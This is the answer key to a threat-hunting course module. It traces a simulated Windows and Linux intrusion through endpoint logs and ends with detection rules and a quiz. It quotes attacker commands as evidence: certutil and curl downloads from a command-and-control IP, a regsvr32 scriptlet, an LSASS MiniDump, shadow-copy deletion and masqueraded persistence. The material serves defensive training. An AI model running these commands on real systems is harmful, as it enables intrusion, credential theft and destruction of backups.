# Answers: Hunting on Endpoints

Course: TH-200, Module 05 · Level 200 (OSTH)

Worked solutions for every exercise, with the reasoning at each decision point and
the dead ends worth knowing. All commands are run from the module's `lab/`
directory. The script `solution/solve.py` runs the whole hunt end-to-end and prints
the expected output of each step — use it to check your work:

```
python3 -I solution/solve.py
```

> Spoilers below. Attempt each exercise first.

---

## Exercise 1 — Baseline the fleet

```
python3 -I scripts/stack.py sysmon --field pair --where EventID=1 --top 4
python3 -I scripts/stack.py auditd --field pair --top 4
```

**Windows tall stacks (benign):**

- `services.exe > svchost.exe` (12) — the Service Control Manager starting service
  hosts. The single most common chain on any Windows host.
- `explorer.exe > WINWORD.EXE` (6) — users double-clicking Office documents. Note:
  Office launched *by the user via explorer* is normal; remember this for Ex 2.
- `explorer.exe > Teams.exe` (4) — ordinary app launch.
- `gpscript.exe > powershell.exe` (4) — the **domain logon script**. PowerShell is
  everywhere and mostly benign; its parent here (`gpscript.exe`) and clean command
  line (`-File \\DC01\NETLOGON\Logon.ps1`) mark it as policy, not attacker. Baseline
  it so you do not chase every `powershell.exe` later.

**Linux tall stacks (benign):** `bash > {docker, cat, grep, ...}` is interactive
admin over SSH; `cron > dash` (3) is the root backup job (`/bin/sh -c
/usr/local/bin/pg_backup.sh`). **`sh` spawned by `cron` is expected** — this is the
key baseline fact that stops you from flagging the web shell's `sh` on the wrong
basis in Ex 2. The web shell is not suspicious because it is `sh`; it is suspicious
because its parent is `nginx` and its uid is `www-data`.

*Why this matters:* LFO only works if you can tell rare-and-expected from
rare-and-unexpected. Exercise 1 builds the mental baseline the rest of the hunt
depends on.

---

## Exercise 2 — Find the initial-access chain

```
python3 -I scripts/stack.py sysmon --field pair --where EventID=1 --bottom 6
python3 -I scripts/stack.py auditd --field pair --bottom 14
```

**Windows:** in the rare tail, **`WINWORD.EXE > powershell.exe`** (count 1) is the
initial access. Word should never spawn PowerShell; this is macro/exploit execution
from the `Invoice_Nov_2026.doc` the user opened from Outlook. Confirm the context:

```
python3 -I scripts/stack.py sysmon --field cmd --where host=FIN-WS-04 --top 40
```

Host `FIN-WS-04`, user `CORP\mbrown`, 09:14. ATT&CK **T1566.001** (spearphishing
attachment) / **T1204.002** (user execution) → **T1059.001** (PowerShell).

**Linux:** **`nginx > sh`** (count 1), uid `33(www-data)`, host `WEB-APP-01`,
09:20 — a web shell. The command is `sh -c id;uname -a`. ATT&CK **T1505.003** (web
shell) / **T1059.004** (Unix shell). Contrast with the baseline `cron > sh`: same
child, completely different, expected parent.

*Dead end:* `OUTLOOK.EXE > WINWORD.EXE` is also rare (count 1) but benign — opening
an attachment. Rarity flagged it; the parent/child semantics clear it. This is the
"rare is not guilty" lesson in miniature.

---

## Exercise 3 — Surface the LOLBins and read their intent

```
python3 -I scripts/stack.py sysmon --field img --where EventID=1 --bottom 12
```

Rare binaries and their verdict (read each one's command line to decide):

| Binary | Command line | Verdict | ATT&CK |
|--------|--------------|---------|--------|
| `certutil.exe` (×2) | `-urlcache -split -f http://198.51.100.77/s.dll ...` | **abuse** (download) | T1105 / T1140 |
| `certutil.exe` (the other) | `-hashfile ...\setup.exe SHA256` | **benign** admin hash check | — |
| `regsvr32.exe` | `/s /n /u /i:C:\Users\Public\s.dll scrobj.dll` | **abuse** (scriptlet load) | T1218.010 |
| `vssadmin.exe` | `delete shadows /all /quiet` | **abuse** (ransomware prep) | T1490 |
| `rundll32.exe` | `comsvcs.dll, MiniDump 712 ...` | **abuse** (LSASS dump) | T1003.001 |
| `whoami.exe` / `net.exe` / `nltest.exe` | `whoami /all`; `net group "Domain Admins" /domain`; `nltest /dclist:corp` | **abuse** (discovery) | T1033 / T1069.002 / T1482 |
| `reg.exe` | `reg add HKCU\...\Run ...` | **abuse** (persistence) | T1547.001 |
| `WMIC.exe` | `/node:FIN-FS-01 ... process call create ...` | **abuse** (lateral) | T1047 |
| `veeamagent.exe` | `--job nightly` (parent `taskeng.exe`) | **benign** backup | — |
| `notepad.exe` | `"...notepad.exe"` | **benign** | — |

**The one rare-but-benign LOLBin to clear:** the `certutil -hashfile` on FIN-WS-12
by `jdoe`. It is `certutil` (rare, matches a LOLBAS entry) but has **no URL and no
file write** — it is a hash check. The discriminator is always the argument, not the
binary name. (Also benign: `rundll32 shell32.dll,Control_RunDLL` on HR-WS-02 — a
normal Control Panel invocation — which is why you never alert on `rundll32` by name.)

---

## Exercise 4 — Decode the stager and find the payload drop

```
python3 -I scripts/stack.py sysmon --field cmd --where 'cmdlen>150'
python3 -I scripts/stack.py sysmon --field cmd --where cmd~urlcache
python3 -I scripts/stack.py sysmon --field DestinationIp --where EventID=3
```

The single length outlier:
`powershell.exe -nop -w hidden -ep bypass -enc JABz...IEX` on FIN-WS-04. You do not
need to base64-decode it — the **signals** are decisive: `-nop` (no profile),
`-w hidden` (hidden window), `-ep bypass` (execution-policy bypass), and `-enc`
(encoded command). Together on a PowerShell spawned by Word, that is a stager.
ATT&CK **T1059.001** + **T1027** (obfuscation).

The `urlcache` filter returns the follow-on:
`certutil.exe -urlcache -split -f http://198.51.100.77/s.dll C:\Users\Public\s.dll`
— ingress tool transfer (**T1105**). The dropped file is `C:\Users\Public\s.dll`
(confirmed by the EID 11 file-create event for the same path).

The EID 3 destination stack shows the odd one out: **`198.51.100.77`** (×1) against
the benign `203.0.113.x` cluster — the stager's call to port **443**. That IP is the
C2 and the pivot indicator for Ex 6.

---

## Exercise 5 — Hunt persistence and credential access

```
python3 -I scripts/stack.py sysmon --field cmd --where cmd~schtasks
python3 -I scripts/stack.py sysmon --field TargetObject --where EventID=13
python3 -I scripts/stack.py sysmon --field SourceImage --where EventID=10
```

**Persistence — two mechanisms:**

1. **Scheduled task (T1053.005):** `schtasks /create /sc minute /mo 30 /tn
   "MicrosoftEdgeUpdateTaskMachineUX" /tr "regsvr32 /s /n /u /i:C:\Users\Public\s.dll
   scrobj.dll"`. The task **name masquerades** as a Microsoft Edge updater; the
   *action* is the same `regsvr32` scriptlet load. The `schtasks` stack also returns
   a benign `schtasks /query /fo LIST` — note creation vs query, and that the benign
   `GoogleUpdate` *firing* is a different event (task execution, not creation).
2. **Run key (T1547.001):** EID 13 sets
   `HKU\...\CurrentVersion\Run\OneDriveSync` to the same `regsvr32` command.
   `OneDriveSync` is a masquerading value name.

Two independent persistence mechanisms pointing at the same payload = high
confidence this is deliberate, not a one-off.

**Credential access (in-memory indicator):** the EID 10 stack shows **one**
`SourceImage`: `rundll32.exe` opening a handle to `lsass.exe` with
`GrantedAccess 0x1410`. Cross-referenced with the EID 1 command line
(`rundll32 ... comsvcs.dll, MiniDump 712 ...`), this is the classic LSASS dump,
**T1003.001**. Why `GrantedAccess` matters: a mask including LSASS read rights
(`0x1010`/`0x1410`) from a non-security process is the discriminator — the mere
existence of a handle is not, since AV/EDR legitimately holds handles to LSASS.

---

## Exercise 6 — Pivot across hosts and platforms

```
python3 -I scripts/stack.py auditd --field cmd --where user~www-data
python3 -I scripts/stack.py sysmon --field pair --where pimg~WmiPrvSE
python3 -I scripts/stack.py sysmon --field cmd --where cmd~delete
```

**The shared indicator is the C2 IP `198.51.100.77`.** It appears in the Windows
EID 3 stager connection *and* in the Linux web-shell command
`curl -s -o /tmp/.sysd http://198.51.100.77/l` run by `www-data`. Same
infrastructure, two platforms → **one campaign**. The `www-data` command stack also
reveals the full web-shell sequence: recon (`id`, `uname -a`, `cat /etc/passwd`),
download + `chmod +x` + execute `/tmp/.sysd`, persistence via `crontab -`
(**T1053.003**), and a SUID search `find / -perm -4000 -type f` (**T1548.001**).

**Lateral movement:** on FIN-WS-04, `wmic /node:FIN-FS-01 /user:CORP\svc_backup
process call create "regsvr32 ..."` (**T1047/T1021**) — and on **FIN-FS-01** the
result appears as `WmiPrvSE.exe > regsvr32.exe` (the `pimg~WmiPrvSE` stack). A
service host spawning a LOLBin on a file server is the remote-execution tell.

**Impact prep:** the `delete` stack returns `vssadmin delete shadows /all /quiet`
on FIN-FS-01 — shadow-copy destruction (**T1490**), the signature pre-encryption
move of ransomware affiliates.

---

## Exercise 7 — The hunt finding (capstone)

A complete write-up in the Module 03 format.

```
HUNT-2026-022   Hunting on Endpoints   TLP:AMBER   Status: CONFIRMED - escalated to IR
Hypothesis: CRIMSON TARPON affiliate gained access via a maldoc on a finance
  workstation, used LOLBins for persistence/cred theft, moved laterally, and
  pivoted to the Linux web app.
Verdict: CONFIRMED (high confidence). Live, multi-host, cross-platform intrusion
  with ransomware-prep activity. Opened IR-2026-074.
```

**Windows chain — FIN-WS-04 (user CORP\mbrown), 2026-11-18:**

| Time (UTC) | Observed | ATT&CK |
|-----------|----------|--------|
| 09:14:02 | `OUTLOOK.EXE > WINWORD.EXE` opens `Invoice_Nov_2026.doc` | T1566.001 / T1204.002 |
| 09:14:48 | `WINWORD.EXE > powershell.exe -nop -w hidden -ep bypass -enc ...` | T1059.001 / T1027 |
| 09:14:50 | EID 3 `powershell.exe -> 198.51.100.77:443` | T1071.001 |
| 09:15:10 | `certutil -urlcache -f http://198.51.100.77/s.dll` → `C:\Users\Public\s.dll` | T1105 / T1140 |
| 09:15:30 | `regsvr32 /s /n /u /i:...s.dll scrobj.dll` | T1218.010 |
| 09:16:00 | `schtasks /create "MicrosoftEdgeUpdateTaskMachineUX" /tr "regsvr32 ..."` | T1053.005 |
| 09:16:05 | Run key `OneDriveSync` = regsvr32 scriptlet (EID 13) | T1547.001 |
| 09:17 | `whoami /all`; `net group "Domain Admins"`; `nltest /dclist` | T1033 / T1069.002 / T1482 |
| 09:19 | `rundll32 comsvcs.dll MiniDump` → lsass (EID 10, `0x1410`) | T1003.001 |
| 09:24 | `wmic /node:FIN-FS-01 ... process call create` → FIN-FS-01 | T1047 / T1021.002 |

**File server — FIN-FS-01:** 09:24:40 `WmiPrvSE.exe > regsvr32.exe` (remote exec);
09:30 `vssadmin delete shadows /all /quiet` (**T1490**).

**Linux chain — WEB-APP-01 (www-data), 09:20–09:21:** `nginx > sh` web shell
(T1505.003/T1059.004) → recon (`id`,`uname`,`cat /etc/passwd`) →
`curl http://198.51.100.77/l -o /tmp/.sysd` (T1105) → `chmod +x` + exec →
`crontab -` persistence (T1053.003) → `find / -perm -4000` (T1548.001).

**Linking indicator:** C2 `198.51.100.77` on both platforms → single campaign.
**Confidence:** HIGH — two persistence mechanisms, LSASS access, lateral movement,
and shadow deletion corroborate each other; the cross-platform C2 reuse is decisive.
**Affected assets:** FIN-WS-04, FIN-FS-01, WEB-APP-01. **Hand-off:** IR (live,
isolate the three hosts now); detection engineering (two rules below).

**Top-2 detection recommendations (for detection engineering):**

1. Alert on `ParentImage` ∈ Office products **AND** `Image` ∈ {powershell, cmd,
   wscript, cscript, mshta, regsvr32, rundll32}. Invariant = Office-spawns-executor;
   FP source = rare admin macros (baseline per team). Very high fidelity.
2. Alert on EID 10 where `TargetImage` = `lsass.exe` and `GrantedAccess` has read
   bits (`0x1010`/`0x1410`) and `SourceImage` is not an allow-listed security tool.
   Invariant = non-security process reading LSASS; FP source = AV/EDR (allow-list by
   signer).

---

## Self-check quiz

1. What does "least-frequency-of-occurrence" mean, and why does it find malware
   without a signature?
2. On Windows Security event 4688, why might the command line be blank, and what is
   the hunting consequence?
3. You stack process `Image` and see `rundll32.exe` run 400 times. Why is that a
   poor field to alert on, and what should you stack/filter instead?
4. Give two parent→child chains that are high-signal anomalies and one that is rare
   but benign in this lab.
5. A rare `certutil.exe` appears. What single piece of the event decides whether it
   is malicious, and what are the two values you compare?
6. Which Sysmon event ID, and which field, lets you detect an LSASS credential dump
   that a process-creation event alone would miss?
7. What indicator tied the Windows intrusion to the Linux web shell, and why is a
   shared indicator across hosts strong evidence?
8. Name the two persistence mechanisms on FIN-WS-04 and the ATT&CK sub-technique of
   each. Why does finding both raise your confidence?
9. The backup job on DB-01 is `cron > sh`, and the web shell is `nginx > sh`. Both
   spawn `sh`. What makes only one of them suspicious?
10. Turn the regsvr32 finding into a detection: what is the behavioral *invariant*
    (the part the attacker cannot trivially change), and which field carries it?

### Answers

1. Group events by a field, count, sort rarest-first; malware is almost always rare
   against a benign baseline, so the short stacks are a small, readable candidate
   set. It needs no prior knowledge of the specific badness — only the environment's
   own statistics.
2. 4688 includes the command line only if the "Include command line in process
   creation events" audit policy is enabled; many fleets never turn it on. A clean
   command-line hunt may therefore be a **data gap**, not an all-clear — verify and
   report it as coverage/gap, not a negative finding.
3. `rundll32.exe` runs legitimately constantly, so image name alone is all noise.
   Stack/filter on the **command line** (e.g. `comsvcs.dll, MiniDump`, odd exports)
   and on the **parent** instead — the abuse is in the arguments and lineage.
4. High-signal: `WINWORD.EXE > powershell.exe` (maldoc) and `nginx > sh` (web shell)
   — also `WmiPrvSE.exe > regsvr32.exe` (lateral). Rare-but-benign:
   `OUTLOOK.EXE > WINWORD.EXE` (opening an attachment) or `gpscript.exe >
   powershell.exe` (logon script).
5. The **command line (arguments)** decides it. Compare the malicious
   `-urlcache -split -f http://...` (download) against the benign `-hashfile ...
   SHA256` (local hash). URL + file write = abuse; neither = benign.
6. Sysmon **EID 10 (ProcessAccess)**; the **`GrantedAccess`** mask on a handle whose
   `TargetImage` is `lsass.exe`. Read rights (`0x1010`/`0x1410`) from a non-security
   `SourceImage` indicate a dump. Process creation alone cannot see the memory read.
7. The C2 IP **`198.51.100.77`**, seen in the Windows EID 3 connection and the Linux
   `curl` by www-data. A shared, non-public indicator across independent hosts is
   strong because coincidental reuse is implausible — it ties them to one actor.
8. Scheduled task `MicrosoftEdgeUpdateTaskMachineUX` (**T1053.005**) and Run key
   `OneDriveSync` (**T1547.001**), both launching the same regsvr32 scriptlet. Two
   independent mechanisms pointing at one payload rule out an accident and corroborate
   intent → higher confidence.
9. The **parent and the user context**. `cron > sh` running a root backup script is
   expected and baselined; `nginx > sh` as `www-data` means the web server is
   executing shell commands — a web shell. Same child binary, different (and
   illegitimate) origin.
10. Invariant: `regsvr32.exe` invoked with an **`/i:` argument** (loading a
    scriptlet), regardless of the DLL path or task name (both trivially changed).
    Field: Sysmon EID 1 **`CommandLine`**. (Near-zero legitimate use → high-fidelity
    rule.)
